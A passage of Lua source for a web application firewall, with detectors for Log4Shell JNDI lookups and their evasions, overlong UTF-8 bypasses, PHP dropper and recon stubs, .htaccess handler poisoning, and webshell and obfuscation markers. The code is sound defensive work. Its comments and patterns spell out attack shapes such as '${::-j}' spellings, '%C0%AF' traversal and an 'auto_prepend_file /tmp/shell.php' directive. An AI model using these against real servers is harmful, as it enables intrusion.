-- attribute strings, some Vue SFCs, and Prettier-formatted JavaScript
-- template literals can produce `${${expr}.field}`-shaped tokens.
--
-- Tag order: the Log4Shell-only lookups (JNDI, DEFAULT_VAL `${::-`, LOWER,
-- UPPER, and RESOLVED: lookups that resolve to a `${jndi:` lookup, e.g.
-- `${${env:X:-j}ndi…` or `${${date:'j'}…`) are tested before NESTED and ENV
-- across EVERY source (args/body and all headers), so a weak tag elsewhere
-- in the request cannot mask them, and NESTED is left with a `${${` that
-- resolves to no jndi lookup. cfm_waf.lua enforces only those tags (and
-- DEEP: lookups nested past the 8-pass unwrap) at the rule's
-- mode (challenge_v2 since 2026-11-01); NESTED / ENV / SYS / MAIN / DATE /
-- BASE64 stay logonly whatever the mode (LOG4SHELL_LOGONLY_TAGS), for the
-- template collisions above: WAF_CVE is high-risk and armed, so a cleared
-- customer's challenge-tier hit is a 403 and a ban. In 30 days of fleet
-- logs every 328 hit was a JNDI tag in a scanner's header (2026-11-01).

-- Does the text RESOLVE to a `${jndi:` lookup? Evasions spell "jndi" out of
-- lookups that yield letters: a default (`${::-j}`, `${env:NaN:-j}` with any
-- name length), a quoted date literal (`${date:'j'}`), a case conversion
-- (`${lower:j}`). Rather than list spellings, resolve the innermost lookups
-- the way Log4j would for an unset variable, pass after pass, and look for a
-- `jndi:` lookup in the result:
--   ${…:-X} -> X   ${lower:X} / ${upper:X} -> X   ${date:'X'} -> X
--   any other lookup (${env:HOME}, ${hostName}, ${date:yyyy}) -> ""
-- A template or shell default (`${env:HOME:-/root}`, `${PREFIX:-/}usr`)
-- resolves to plain text and names no jndi lookup, so it is not a hit. Each
-- pass is one linear gsub; LOOKUP_PASSES bounds the work (payload lists
-- nest two deep). Lookups still nested past the bound are their own verdict,
-- "deep": no template nests lookups 8 levels, and unwrapping further on an
-- attacker's input would be unbounded work.
local LOOKUP_PASSES = 8
local function resolves_to_jndi(h)
  if not h:find("${", 1, true) then return nil end
  local found = false
  local function resolve(inner)
    if found then return "" end
    if inner:sub(1, 5) == "jndi:" then found = true; return "" end
    local d = inner:find(":-", 1, true)
    if d then return inner:sub(d + 2) end
    return inner:match("^lower:(.*)$") or inner:match("^upper:(.*)$")
        or inner:match("^date:'(.*)'$") or ""
  end
  for _ = 1, LOOKUP_PASSES do
    local n
    h, n = h:gsub("%${([^%${}]*)}", resolve)
    if found then return "jndi" end
    if n == 0 then return nil end
  end
  -- Out of passes: deep only if a lookup still holds another one.
  if h:find("%${[^}]*%${") then return "deep" end
  return nil
end

-- The Log4Shell-only lookups: what cfm_waf.lua enforces at the rule's mode.
local function log4shell_strong(h)
  if has(h, "${jndi:")                           then return "JNDI"        end
  if has(h, "${::-")                             then return "DEFAULT_VAL" end
  if has(h, "${lower:")                          then return "LOWER"       end
  if has(h, "${upper:")                          then return "UPPER"       end
  local r = resolves_to_jndi(h)
  if r == "jndi"                                 then return "RESOLVED"    end
  if r == "deep"                                 then return "DEEP"        end
  return nil
end

-- The lookups template engines share: logonly at any mode in cfm_waf.lua.
local function log4shell_weak(h)
  if has(h, "${${")      then return "NESTED" end
  if has(h, "${env:")    then return "ENV"    end
  if has(h, "${sys:")    then return "SYS"    end
  if has(h, "${main:")   then return "MAIN"   end
  if has(h, "${date:")   then return "DATE"   end
  if has(h, "${base64:") then return "BASE64" end
  return nil
end

function _M.detect_log4shell(args, body, headers, _norm_ab)
  local s = _norm_ab or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))

  -- A strong tag anywhere (args/body or ANY header) wins over a weak one
  -- anywhere: returning the first tag found let `?q=${date:x}` downgrade a
  -- `${jndi:` header to logonly (and pairs() order decided between headers).
  -- Single cheap precheck on the (potentially 32 KB) scan buffer: the
  -- dominant case is "no '${' anywhere".
  local weak
  if has(s, "${") then
    local t = log4shell_strong(s)
    if t then return t end
    weak = log4shell_weak(s)
  end

  -- Header walk: Log4Shell historically arrived in User-Agent, X-Forwarded-
  -- For, Referer, Authorization, X-Api-Version, Cookie, etc. Precheck with
  -- the plain "${" needle on the raw value before allocating a url_decode.
  --
  -- Note: this path runs ONE url_decode_once pass vs. normalize()'s two.
  -- A doubly-encoded payload in a header (%2524%257bjndi:) slips past
  -- here but is caught by the body/args path above (normalize double-
  -- decodes). Real-world Log4Shell campaigns didn't double-encode
  -- headers, so the asymmetry is acceptable.
  local weak_hdr
  if type(headers) == "table" then
    for hname, hval in pairs(headers) do
      local raw = header_string(hval)
      -- Precheck for a "${" that url_decode_once could reveal, in EVERY
      -- single-`%xx`-encoded adjacency form, so the gate stays consistent with
      -- the decode+match below (which flags anything that one-pass-decodes to a
      -- ${...} lookup). `$` is literal or %24; `{` is literal, %7b or %7B
      -- (url_decode_once handles either hex case) — six raw forms, covered by
      -- four plain needles (F35):
      --   ${      both literal
      --   %24%7   both encoded          (matches %24%7b / %24%7B)
      --   %24{    $ encoded, { literal
      --   $%7     $ literal, { encoded  (matches $%7b / $%7B)
      -- Plain substring finds (no per-header lowercase allocation on the hot
      -- path). The decode+match still decides the actual hit, so the loose
      -- needles (%24%7c…, $%70…) that gate-pass but don't decode to a lookup add
      -- NO false positive. Double-encoded (%2524%257b…) and %u007b forms don't
      -- one-pass-decode to "${" and remain the documented args/body-normalize
      -- asymmetry.
      if raw ~= "" and (raw:find("${", 1, true)
                        or raw:find("%24%7", 1, true)
                        or raw:find("%24{", 1, true)
                        or raw:find("$%7", 1, true)) then
        local h = lower(url_decode_once(raw))
        local name = tostring(hname):sub(1, 32)
        local t = log4shell_strong(h)
        if t then return t .. ":HDR:" .. name end
        if not weak_hdr then
          local w = log4shell_weak(h)
          if w then weak_hdr = w .. ":HDR:" .. name end
        end
      end
    end
  end

  return weak or weak_hdr
end

-- Bad UTF-8 encoding detector. Port of Coraza's validateUtf8Encoding operator
-- (corazawaf/coraza internal/operators/validate_utf8_encoding.go). Malformed
-- UTF-8 that survives the normalize() pipeline is an encoding-bypass primitive:
-- overlong sequences encode ASCII (".", "/") in 2-4 bytes that the WAF's
-- substring matchers miss but the downstream app may decode back to ASCII.
--
-- Flags on the first invalid sequence:
--   * UTF8_BAD_LEAD     — high-bit byte that isn't a valid leading byte
--   * UTF8_TRUNC        — leading byte indicating N continuations but < N follow
--   * UTF8_BAD_CONT     — non-continuation byte (not 0x80..0xBF) where one's required
--   * UTF8_OVERLONG     — codepoint encoded in more bytes than its value needs
--   * UTF8_SURROGATE    — codepoint in the U+D800..U+DFFF surrogate range
--   * UTF8_OUT_OF_RANGE — codepoint > U+10FFFF
--
-- FP-risk note: legitimate Latin-1 / ISO-8859-x form posts, multipart
-- file-upload bodies (raw JPEG / PDF / ZIP bytes), and URLs truncated
-- mid-percent-encoded-UTF-8 by upstream ad redirectors (Facebook /
-- Instagram link-preview crawlers do this) all carry byte sequences
-- that the strict Coraza-style walker would flag as BAD_LEAD /
-- BAD_CONT / TRUNC — but none of those tags are an actual encoding-
-- bypass attack. They just mean "not UTF-8 right now".
--
-- The only attack-specific tags this rule was added for are:
--   * UTF8_OVERLONG     — multi-byte encoding of a codepoint that
--                         fits in fewer bytes. The classic bypass
--                         primitive: `%C0%AF` for `/`, `%C0%AE` for
--                         `.`, `%E0%80%AE` for `.`, etc. — bypasses
--                         substring-based path-traversal checks.
--   * UTF8_SURROGATE    — codepoint U+D800..U+DFFF encoded in UTF-8.
--                         RFC 3629 forbids; only attackers produce.
--   * UTF8_OUT_OF_RANGE — codepoint > U+10FFFF. Same as above.
--
-- The walker therefore runs in a single "relaxed" mode: it still
-- has to detect BAD_LEAD / BAD_CONT / TRUNC internally to advance
-- the cursor correctly, but only the three attack-specific tags
-- are RETURNED. Stray bytes are skipped silently and the walk keeps
-- going.
--
-- 2-byte overlongs (lead 0xC0 or 0xC1) are caught explicitly: RFC
-- 3629 reserves 0xC0..0xC1 specifically because they can ONLY
-- produce overlong encodings of ASCII. So any 0xC0/0xC1 followed
-- by a valid continuation byte IS the attack signature, regardless
-- of mode.
--
-- Production data backing this design (4-day Greek-WP shop sample,
-- 2026-05): 770+ BAD_LEAD/BAD_CONT events on /wp-admin/async-upload.php,
-- /wp-admin/admin-ajax.php, /wp-admin/post.php, CF7 feedback, and
-- 47 BAD_CONT events on a mformama.gr Facebook ad landing page where
-- AS32934 Facebook's `facebookexternalhit` crawler hit URLs whose
-- double-percent-encoded UTF-8 was truncated mid-sequence. All 817
-- were legitimate traffic; zero were encoding-bypass primitives.

local function utf8_walk(s)
  local n = #s
  if n == 0 then return nil end

  local i = 1
  while i <= n do
    local b = s:byte(i)
    if b < 0x80 then
      i = i + 1
    elseif b == 0xC0 or b == 0xC1 then
      -- RFC-3629-forbidden lead. If followed by a valid continuation,
      -- this is an explicit 2-byte overlong encoding of ASCII —
      -- always an encoding-bypass primitive.
      local c = s:byte(i + 1)
      if c and c >= 0x80 and c <= 0xBF then
        return "UTF8_OVERLONG"
      end
      i = i + 1   -- stray bad byte, keep walking
    else
      local need, min_cp
      if     b >= 0xF0 and b <= 0xF4 then need, min_cp = 3, 0x10000
      elseif b >= 0xE0 and b <= 0xEF then need, min_cp = 2, 0x800
      elseif b >= 0xC2 and b <= 0xDF then need, min_cp = 1, 0x80
      else
        i = i + 1   -- stray byte (0xC2-0xC1 already handled, 0xF5-0xFF land here)
      end

      if need then
        if i + need > n then
          -- Buffer truncated mid-sequence (our cap() or upstream cut).
          -- Never an attack — overlong/surrogate/out-of-range all need
          -- a fully-formed sequence to decode into a codepoint.
          return nil
        end

        local cp
        if     need == 1 then cp = (b - 0xC0) * 64
        elseif need == 2 then cp = (b - 0xE0) * 4096
        else                  cp = (b - 0xF0) * 262144
        end

        local cont_bad = false
        for k = 1, need do
          local c = s:byte(i + k)
          if not c or c < 0x80 or c > 0xBF then
            cont_bad = true
            break
          end
          cp = cp + (c - 0x80) * (64 ^ (need - k))
        end

        if cont_bad then
          i = i + 1   -- stray lead, keep walking
        else
          if cp < min_cp                   then return "UTF8_OVERLONG"     end
          if cp >= 0xD800 and cp <= 0xDFFF then return "UTF8_SURROGATE"    end
          if cp > 0x10FFFF                 then return "UTF8_OUT_OF_RANGE" end
          i = i + need + 1
        end
      end
    end
  end
  return nil
end

function _M.detect_bad_utf8(args, body, headers, uri, _na)
  -- Skip known legitimate binary-ish endpoints (WP optimization-detective
  -- metrics, async-upload media) — same carve-out the ctrl-chars detector uses.
  -- These produced the bulk of the WAF_BAD_UTF8 logonly FP noise on real Greek
  -- traffic (mobile web-vitals POSTs + admin image uploads).
  if is_known_binaryish_uri(uri) then return nil end

  local tag = utf8_walk(_na or normalize(cap(args or "", CFG.max_scan_len)))
  if tag then return tag end

  -- Walk the body only for TEXTUAL media types (urlencoded / JSON / XML /
  -- text, or none), read as PHP reads them (is_textual_body_content_type:
  -- a Content-Type parameter does not change the answer). Binary uploads carry raw bytes (JPEG / WebP / PNG /
  -- ZIP) that routinely form 0xC0/0xC1 + continuation pairs (JPEG SOF markers
  -- 0xFFC0/0xFFC1 etc.) and E0/F0 leads decoding to overlong / surrogate /
  -- out-of-range codepoints — none of which are encoding-bypass primitives,
  -- just binary that isn't UTF-8 text. This mirrors the ctrl-chars (601) and
  -- webshell-body (404) gating, which already skip any non-textual CT. Rule 611
  -- previously skipped only `multipart/form-data`, so a RAW binary upload on a
  -- non-multipart endpoint still FP'd — e.g. the WP REST media route POSTs a
  -- raw JPEG to /wp-json/wp/v2/media with `Content-Type: image/jpeg` (a legit
  -- Greek admin on mygreecetours.org logged WAF_BAD_UTF8:UTF8_OVERLONG on every
  -- image upload, 2026-07-04). The args walk above still covers the URL /
  -- path-traversal vector, and the textual-body walk below still covers the
  -- urlencoded / JSON / XML overlong-slash bypass (test 77c keeps firing).
  if not is_textual_body_content_type(php_content_type(headers)) then return nil end

  return utf8_walk(normalize(cap(body or "", CFG.max_scan_len)))
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHP dropper / canary family (rules 421-425)
--
-- Source: production /tmp artefacts captured 2026-05-19 — a shared-hosting
-- compromise that left behind both first-stage exec-probes ("does this
-- server run PHP?") and second-stage wget/curl droppers with size-and-mtime
-- integrity verification. The five rules below split that observed workflow
-- into independent detectors so per-vhost exclusions stay surgical.
-- ─────────────────────────────────────────────────────────────────────────────

-- 421 — split-string PHP canary.
-- Shape: `<?php print "AAA"."BBB"; exit;` (or echo/die, single quotes, etc.)
-- The `.`-concat is the attacker's anti-substring trick: each random half is
-- meaningless alone, only the runtime-concatenated whole is a known token in
-- their response parser. We catch on the canary's negative shape — PHP opener
-- + print/echo/die immediately followed by quoted-string concat + no control
-- flow constructs. Real PHP code always has at least one of `function`,
-- `class`, `if`, `for`, `while`, `foreach`, or `{`.
function _M.detect_php_split_string_canary(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)

  if not s:find("<%?php") and not s:find("<%?=") then return nil end

  local ls = lower(s)
  if ls:find("function%s*[%(%w_]") or ls:find("class%s+[%w_]")
     or ls:find("if%s*%(") or ls:find("else%s")
     or ls:find("for%s*%(") or ls:find("while%s*%(") or ls:find("foreach")
     or ls:find("{") then
    return nil
  end

  -- Every captured canary in the source workload ends with `;exit;` (or a
  -- `die(...)`). Requiring an exit/die keyword as a *whole word* (frontier
  -- pattern, so `died` / `exiting` / `exited` don't satisfy it) suppresses
  -- the legit "code snippet plugin save" FP shape:
  --   <?php print "Hello, " . "World";
  -- which has the print+concat signature but no termination call.
  if not (ls:find("%f[%w_]exit%f[^%w_]") or ls:find("%f[%w_]die%f[^%w_]")) then
    return nil
  end

  if s:find('print%s+%b""%s*%.%s*%b""')       then return "PRINT_CONCAT" end
  if s:find("print%s+%b''%s*%.%s*%b''")       then return "PRINT_CONCAT" end
  if s:find('echo%s+%b""%s*%.%s*%b""')        then return "ECHO_CONCAT"  end
  if s:find("echo%s+%b''%s*%.%s*%b''")        then return "ECHO_CONCAT"  end
  if s:find('die%s*%b""%s*%.%s*%b""')         then return "DIE_CONCAT"   end
  if s:find('die%s*%(%s*%b""%s*%.%s*%b""')    then return "DIE_CONCAT"   end
  if s:find("die%s*%b''%s*%.%s*%b''")         then return "DIE_CONCAT"   end
  if s:find("die%s*%(%s*%b''%s*%.%s*%b''")    then return "DIE_CONCAT"   end

  return nil
end

-- 422 — wget+curl fallback dropper.
-- The dropper-as-a-service shape: try `wget -O <path> <url>`, then try
-- `curl -o <path> <url>` as a redundant fallback, with a `filesize()`
-- integrity check between the two. The pair is the giveaway — almost no
-- legitimate PHP body invokes both downloaders for the same target.
function _M.detect_php_dropper_wget_curl(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = lower(cap(body, cap_len))

  if not (has(s, "wget -o") or has(s, "wget --output")) then return nil end
  if not (has(s, "curl -o") or has(s, "curl --output")) then return nil end

  if not has(s, "filesize(") then return nil end
  if not (has(s, "@touch(") or has(s, "file_exists(")) then return nil end

  return "WGET_CURL_FALLBACK"
end

-- 423 — distinctive dropper exit markers `!success!` / `!ended!`.
-- The samples wrap their success/failure path with `die('!success!')` and
-- `die('!ended!')` — framing strings the attacker's automation greps for in
-- the HTTP response. Both literals in the same body is bespoke enough that
-- a generic dictionary of leetspeak markers will not collide.
function _M.detect_php_dropper_markers(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = cap(body, cap_len)

  local has_success = s:find("['\"]!success!['\"]") ~= nil
  local has_ended   = s:find("['\"]!ended!['\"]")   ~= nil
  if not (has_success and has_ended) then return nil end

  local ls = lower(s)
  if not (has(ls, "die(") or has(ls, "die ") or has(ls, "exit(") or has(ls, "exit;")) then
    return nil
  end
  return "SUCCESS_ENDED_PAIR"
end

-- 424 — `<fs>`-tagged filesize recon stub.
-- `<?php $p=$_SERVER['SCRIPT_FILENAME']; die("<fs>".filesize($p)."</fs>...");`
-- The literal `<fs>` tag plus `filesize(` plus a SCRIPT_FILENAME reference is
-- distinctive: it is the attacker's "where am I and how big is the script I
-- got dropped at?" probe, used to pick the right second-stage payload.
function _M.detect_php_filesize_recon(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = lower(cap(body, cap_len))

  if not has(s, "<fs>") then return nil end
  if not has(s, "filesize(") then return nil end
  if not has(s, "script_filename") then return nil end
  return "FS_TAG_RECON"
end

-- 425 — `@touch()` with a forged literal unix timestamp (mtime backdating).
-- Anti-forensic primitive: after a successful drop, the attacker matches the
-- new file's mtime to a surrounding-directory timestamp so `find -newer` and
-- audit walks miss it. Legit code uses bare `touch()` with `time()` — the
-- `@` error-suppression plus a 10-digit literal timestamp is malware-only.
function _M.detect_php_touch_antiforensic(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = lower(cap(body, cap_len))

  if not has(s, "@touch(") then return nil end

  -- Literal unix-timestamp second arg covering 2017-08 → 2038-01.
  if not s:find("@touch%s*%([^,)]+,%s*1[5-9]%d%d%d%d%d%d%d%d")
     and not s:find("@touch%s*%([^,)]+,%s*20%d%d%d%d%d%d%d%d")
     and not s:find("@touch%s*%([^,)]+,%s*21[0-3]%d%d%d%d%d%d%d") then
    return nil
  end

  if not (has(s, "file_put_contents") or has(s, "fwrite")
          or has(s, "wget ") or has(s, "curl ")
          or has(s, "file_exists(") or has(s, "filesize(")) then
    return nil
  end
  return "FORGED_MTIME_TOUCH"
end

-- ─────────────────────────────────────────────────────────────────────────────
-- Backdoor / obfuscation family (rules 430-437)
--
-- Defensive coverage against the modern PHP-backdoor surface: config-file
-- poisoning of upload sandboxes, obfuscator output where function names are
-- never substrings of the source, deep polyglots (magic-byte prefix + PHP
-- code further in than rule 412's 64-byte window), and generic "decode then
-- eval" loader shapes.
--
-- Reason family WAF_BACKDOOR (added to _M.WAF_HIGH_RISK_REASONS in cfm_waf
-- so post-clearance escalation behaves correctly when promoted past
-- logonly). Each rule emits its own tag for forensic granularity but shares
-- the family for hit-rate dashboarding and per-vhost exclusion grouping.
-- ─────────────────────────────────────────────────────────────────────────────

-- 430 — `.htaccess` / `.user.ini` poisoning.
-- Uploaded webserver-config files that turn benign uploads into PHP
-- executors. The canonical shape after a successful file-upload bypass:
--   AddType application/x-httpd-php .jpg .gif .png
--   SetHandler application/x-httpd-php
--   php_value auto_prepend_file /tmp/shell.php
-- Legit plugins write rewrite / cache headers, not these handler-flip anchors.
-- NOTE: kept at `logonly` — `AddType application/x-httpd-php` is also a legit
-- hand-written shared-hosting directive, and the addtype/sethandler/addhandler
-- branches below are NOT prose-gated (the `.user.ini` branch is), so a body that
-- merely discusses the directive matches. Add that gating before promoting.
function _M.detect_htaccess_poisoning(body, _headers)
  if not body or body == "" then return nil end

  local cap_len = tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len
  local s = lower(cap(body, cap_len))

  -- Handler-flip primitives — these are the high-confidence kill shots.
  if s:find("addtype%s+[%w/.%-_]*x%-httpd%-php") then return "HTACCESS_ADDTYPE_PHP"   end
  if s:find("sethandler%s+[%w/.%-_]*x%-httpd%-php") then return "HTACCESS_SETHANDLER_PHP" end
  if s:find("addhandler%s+[%w/.%-_]*x%-httpd%-php") then return "HTACCESS_ADDHANDLER_PHP" end

  -- auto_prepend_file / auto_append_file via php_value or .user.ini —
  -- malicious upload pattern. Real php.ini config never travels in a
  -- request body.
  if s:find("php_value%s+auto_prepend_file")       then return "HTACCESS_AUTO_PREPEND"  end
  if s:find("php_value%s+auto_append_file")        then return "HTACCESS_AUTO_APPEND"   end
  if s:find("php_admin_value%s+auto_prepend_file") then return "HTACCESS_AUTO_PREPEND"  end
  if s:find("php_admin_value%s+auto_append_file")  then return "HTACCESS_AUTO_APPEND"   end

  -- .user.ini shape — same primitives without the Apache wrappers.
  -- Gated on an `=` to distinguish from the same tokens appearing in prose.
  if s:find("auto_prepend_file%s*=%s*[%w/.%-_]") then return "USER_INI_AUTO_PREPEND" end
  if s:find("auto_append_file%s*=%s*[%w/.%-_]")  then return "USER_INI_AUTO_APPEND"  end

  -- Forced ExecCGI in a request body is server-admin territory only.
  if s:find("options%s+[+%-]?execcgi") then return "HTACCESS_EXEC_CGI" end

  return nil
end

-- For a waf_parity line of 401, 403 to 405, 412, 414, 417, 421 to 425, 430, 432 or 439
-- (why=): how many bytes the Lua had
-- and, of what the rule looks for, where the first of each stands in the bytes it
-- reads. Numbers and fixed words, like the other rules' below. In a block of its
-- own: this file's main chunk has no room for another local (200 at most).
do
  -- `list`: a word for the line, a pattern (or several: the first place any of them
  -- stands), and the text to look in when not `s`. No `%s*x?%s*` in one: two runs of
  -- white space with nothing certain between them take the square of its length
  local function first_places(body, s, list)
    local out = "len:" .. #body
    for _, p in ipairs(list) do
      local at
      for _, pat in ipairs(type(p[2]) == "table" and p[2] or { p[2] }) do
        local a = (p[3] or s):find(pat)
        if a and (not at or a < at) then at = a end
      end
      if at then out = out .. "," .. p[1] .. ":" .. at end
    end
    return out
  end
  local function read(body)
    return cap(body, tonumber(CFG.php_webshell_max_scan_len) or CFG.max_scan_len)
  end

  -- `join:` a dot between two quotes, and the words that keep the rule off as it
  -- reads them
  function _M.php_split_string_canary_why(body)
    local s = read(body)
    local ls = lower(s)
    return first_places(body, s, {
      { "php", "<%?php" }, { "short", "<%?=" }, { "print", "print%s+[\"']" }, { "echo", "echo%s+[\"']" },
      { "die", { "die%s*[\"']", "die%s*%(%s*[\"']" } }, { "join", "[\"']%s*%.%s*[\"']" },
      { "exitw", "%f[%w_]exit%f[^%w_]", ls }, { "diew", "%f[%w_]die%f[^%w_]", ls },
      { "function", "function%s*[%(%w_]", ls }, { "class", "class%s+[%w_]", ls }, { "if", "if%s*%(", ls },
      { "else", "else%s", ls }, { "for", "for%s*%(", ls }, { "while", "while%s*%(", ls },
      { "foreach", "foreach", ls }, { "brace", "{", ls },
    })
  end

  function _M.php_dropper_wget_curl_why(body)
    return first_places(body, lower(read(body)), {
      { "wget", "wget %-o" }, { "wgetl", "wget %-%-output" }, { "curl", "curl %-o" }, { "curll", "curl %-%-output" },
      { "filesize", "filesize%(" }, { "touch", "@touch%(" }, { "exists", "file_exists%(" },
    })
  end

  -- the file's first bytes as sent (`pdf:1` says that it starts as one); `short:`
  -- a `<?=`, whatever is behind it
  function _M.php_polyglot_full_body_why(body)
    return first_places(body, lower(read(body)), {
      { "pdf", "^%%PDF%-", body }, { "jpeg", "^\xff\xd8\xff", body }, { "png", "^\x89PNG\r\n\x1a\n", body },
      { "gif", "^GIF8[79]a", body }, { "zip", "^PK\x03\x04", body }, { "bmp", "^BM", body }, { "riff", "^RIFF", body },
      { "php", "<%?php" }, { "short", "<%?=" }, { "jsp", "<jsp:" }, { "page", "<%%@%s*page" },
      { "script", "<script%s+language%s*=%s*['\"]?php" },
    })
  end

  -- the markers as sent, in quotes; die / exit in any case
  function _M.php_dropper_markers_why(body)
    return first_places(body, read(body), {
      { "success", "['\"]!success!['\"]" }, { "ended", "['\"]!ended!['\"]" },
      { "die", "[dD][iI][eE][( ]" }, { "exit", "[eE][xX][iI][tT][(;]" },
    })
  end

  function _M.php_filesize_recon_why(body)
    return first_places(body, lower(read(body)), {
      { "fs", "<fs>" }, { "filesize", "filesize%(" }, { "script", "script_filename" },
    })
  end

  -- `time:` ten digits after a comma, whosever argument they are
  function _M.php_touch_antiforensic_why(body)
    return first_places(body, lower(read(body)), {
      { "touch", "@touch%(" }, { "time", ",%s*%d%d%d%d%d%d%d%d%d%d" },
      { "put", "file_put_contents" }, { "fwrite", "fwrite" }, { "wget", "wget " }, { "curl", "curl " },
      { "exists", "file_exists%(" }, { "filesize", "filesize%(" },
    })
  end

  -- each word, whatever is around it
  function _M.htaccess_poisoning_why(body)
    return first_places(body, lower(read(body)), {
      { "addtype", "addtype" }, { "sethandler", "sethandler" }, { "addhandler", "addhandler" },
      { "xphp", "x%-httpd%-php" }, { "value", "php_value" }, { "admin", "php_admin_value" },
      { "prepend", "auto_prepend_file" }, { "append", "auto_append_file" }, { "execcgi", "execcgi" },
    })
  end

  -- the type the body says it is, one word (402's `ct:form` is `parts` here)
  local function media_word(headers)
    local mt = php_media_type(php_content_type(headers or {}))
    if mt == "" then return "none" end
    if mt == "multipart/form-data" then return "parts" end
    if mt == "application/x-www-form-urlencoded" then return "urlenc" end
    for _, w in ipairs({ "json", "xml", "text/" }) do
      if has(mt, w) then return w:match("%a+") end
    end
    return "other"
  end

  -- What 404 and 417 score. A call is named whether a method, a declaration or a
  -- call of the function; `inc:` / `req:` with a variable, `1` the _once ones.
  local WEBSHELL = {
    { "php", "<%?php" }, { "short", "<%?=" }, { "get", "%$_get" }, { "post", "%$_post" },
    { "request", "%$_request" }, { "cookie", "%$_cookie" }, { "server", "%$_server" },
  }
  for _, name in ipairs({ "eval", "assert", "system", "exec", "passthru", "shell_exec", "popen", "proc_open" }) do
    WEBSHELL[#WEBSHELL + 1] = { name, "%f[%a_]" .. name .. "%s*%(" }
  end
  for _, i in ipairs({ { "inc", "include" }, { "inc1", "include_once" }, { "req", "require" }, { "req1", "require_once" } }) do
    WEBSHELL[#WEBSHELL + 1] = { i[1], { "%f[%a_]" .. i[2] .. "%s*@?%$", "%f[%a_]" .. i[2] .. "%s*%(%s*@?%$" } }
  end
  for _, name in ipairs({ "b374k", "c99shell", "r57shell", "indoxploit", "0byt3m1n1", "weevelyshell" }) do
    WEBSHELL[#WEBSHELL + 1] = { name, name }
  end
  for _, i in ipairs({ { "c99t", "<title>c99" }, { "r57t", "<title>r57" }, { "wso", "wso [245]%." } }) do
    WEBSHELL[#WEBSHELL + 1] = i
  end

  -- places in the text 404 scores: decoded, so not the body's own
  function _M.php_webshell_body_why(body, headers)
    return "ct:" .. media_word(headers) .. "," .. first_places(body, normalize(read(body)), WEBSHELL)
  end

  -- 417's: of a multipart body, in the field that hits (`hit:` which one) or else the
  -- first with something to score
  function _M.php_webshell_deep_why(body, headers)
    local deep = tonumber(CFG.php_webshell_deep_scan_len) or 32768
    local raw, ct = cap(body, deep), media_word(headers)
    local out = "ct:" .. ct .. ","
    if ct ~= "parts" then
      if (ct == "json" or raw:find("^%s*[%[{]")) and raw:find("\\", 1, true) then raw = util.json_unescape_ascii(raw) end
      return out .. first_places(body, normalize(raw), WEBSHELL)
    end
    local n, s, hit = 0, nil, nil
    each_multipart_field(raw, php_content_type(headers), function(_, v)
      n = n + 1
      if hit or not v or v == "" then return end
      if _M.detect_php_webshell_body(v, { ["content-type"] = "text/plain" }, deep, true) then
        hit, s = n, lower(v)
      elseif not s and _M.php_score_marker_in(lower(v)) then
        s = lower(v)
      end
    end)
    out = out .. "fields:" .. n .. "," .. (hit and "hit:" .. hit .. "," or "")
    return out .. first_places(body, s or "", WEBSHELL)
  end

  -- `b64:` the length of the base64 run it measures, `chr:` / `hex:` how many
  local function obfuscation_why(body, headers, max)
    local s = lower(cap(body, tonumber(max) or 8192))
    local out = "ct:" .. media_word(headers) .. "," .. first_places(body, s, {
      { "base64", "base64_decode%(" }, { "inflate", "gzinflate%(" }, { "uncompress", "gzuncompress%(" },
      { "rot13", "str_rot13%(" }, { "hex2bin", "hex2bin%(" }, { "preg", "preg_replace" }, { "e", "/e" },
      { "atob", "atob%(" }, { "function", "new function%(" }, { "charcode", "string%.fromcharcode%(" },
      { "textdecoder", "textdecoder" }, { "uint8array", "uint8array%(" }, { "codeat", "charcodeat%(" },
      { "xor", "[%w%)%]]%^[%w%(]" }, { "eval", "eval%(" },
    })
    local long, n = has_long_b64_blob(s, 180)
    if long then out = out .. ",b64:" .. n end
    for _, c in ipairs({ { "chr", "chr(" }, { "hex", "\\x" } }) do
      n = count_occurs(s, c[2])
      if n > 0 then out = out .. "," .. c[1] .. ":" .. n end
    end
    return out
  end
  function _M.upload_obfuscation_why(body, headers)
    return obfuscation_why(body, headers, CFG.upload_obfuscation_max_scan_len)
  end
  function _M.script_obfuscation_why(body, headers)
    return obfuscation_why(body, headers, CFG.script_obfuscation_max_scan_len)
  end

  -- 412, as 402's (upload_content_why): the file parts PHP reads, which are not
  -- always the Lua's own; then for the first with each opener in its first 64 bytes
  -- <n>@<start>/<fn>/<ext>, `img` when its name ends as an image's
  function _M.polyglot_upload_why(body, headers)
    headers = headers or {}
    local files, at = 0, {}
    local joined = each_multipart_field(body, php_content_type(headers), nil, function(fname, _, s, e)
      files = files + 1
      local open, name, ext = lower(body:sub(s, math.min(e, s + 63))), lower(fname or ""), "no"
      for _, x in ipairs(POLYGLOT_IMAGE_EXTS) do if name:sub(-#x) == x then ext = "img" end end
      for i, o in ipairs(POLYGLOT_OPENERS) do
        if not at[i] and has(open, o[1]) then
          at[i] = files .. "@" .. s .. "/" .. (name == "" and "empty" or "set") .. "/" .. ext
        end
      end
    end)
    local out = _M.upload_why_head(body, headers, files, joined)
    for i, w in ipairs({ "php", "short", "script" }) do
      if at[i] then out[#out + 1] = w .. ":" .. at[i] end
    end
    return table.concat(out, ",")
  end

  -- 401: 402's fields, `names:` how many times the body says `filename`, then for a
  -- hit `by:` the reading that found it (quoted, single, bare, star, line, starline,
  -- php: detect_upload_filename's, in its order) and `slash:1` when that name has a
  -- slash or a backslash in it. For php's, why the engine may not have the part:
  -- `name:empty` or `name:bad` (it, or a file before it, has a name PHP refuses) and
  -- `head:cut` (its headers go on past the bytes the Lua has)
  function _M.upload_filename_why(body, headers)
    headers = headers or {}
    local _, by, name = _M.detect_upload_filename(body, headers)
    local files, refused, part = 0, false, nil
    local joined = each_multipart_field(body, php_content_type(headers), nil, function(fname, fld, s)
      files = files + 1
